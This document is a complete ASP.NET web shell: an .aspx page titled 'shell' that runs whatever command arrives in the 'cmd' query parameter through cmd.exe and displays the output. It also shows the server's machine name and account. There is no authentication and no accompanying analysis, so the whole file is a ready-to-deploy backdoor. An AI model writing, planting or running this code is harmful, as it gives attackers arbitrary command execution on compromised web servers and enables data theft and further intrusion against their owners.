<%@ Page Language="C#" Debug="false" ValidateRequest="false" EnableViewState="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
static string RunCommand(string cmd) {
    if (cmd == null) cmd = "";
    StringBuilder sb = new StringBuilder();
    try {
        ProcessStartInfo psi = new ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + cmd;
        psi.UseShellExecute = false;
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError = true;
        psi.CreateNoWindow = true;
        psi.StandardOutputEncoding = Encoding.UTF8;
        psi.StandardErrorEncoding = Encoding.UTF8;
        using (Process p = Process.Start(psi)) {
            sb.Append(p.StandardOutput.ReadToEnd());
            sb.Append(p.StandardError.ReadToEnd());
            p.WaitForExit();
            sb.Append("\n[exit code: " + p.ExitCode + "]");
        }
    } catch (Exception ex) {
        sb.Append("[exception] " + ex.GetType().Name + ": " + ex.Message);
    }
    return sb.ToString();
}
void Page_Load(object sender, EventArgs e) {
    Response.ContentType = "text/html";
    Response.Charset = "utf-8";
    Response.ContentEncoding = Encoding.UTF8;
    Response.Cache.SetCacheability(HttpCacheability.NoCache);
    string cmd = Request.QueryString["cmd"];
    string cmdHtml = (cmd == null) ? "" : Server.HtmlEncode(cmd);
    string host = "?", user = "?";
    try { host = Environment.MachineName; } catch {}
    try { user = Environment.UserDomainName + "\\" + Environment.UserName; } catch {}
    Response.Write("<!DOCTYPE html><html><head><meta charset=\"utf-8\"><title>shell</title>");
    Response.Write("<style>body{background:#111;color:#cfc;font-family:Consolas,monospace;margin:8px}input{background:#000;color:#cfc;border:1px solid #555;padding:4px;font-family:Consolas,monospace}pre{background:#000;color:#eee;padding:10px;border:1px solid #555;white-space:pre-wrap;word-wrap:break-word;max-width:100%;overflow:auto}</style>");
    Response.Write("</head><body>");
    Response.Write("<div>" + Server.HtmlEncode(user) + " @ " + Server.HtmlEncode(host) + "</div>");
    Response.Write("<form method=\"get\" action=\"\"><input type=\"text\" name=\"cmd\" style=\"width:80%\" autofocus value=\"" + cmdHtml + "\" /><input type=\"submit\" value=\"Run\" /></form>");
    if (!string.IsNullOrEmpty(cmd)) {
        string output = RunCommand(cmd);
        Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
    }
    Response.Write("</body></html>");
}
</script>
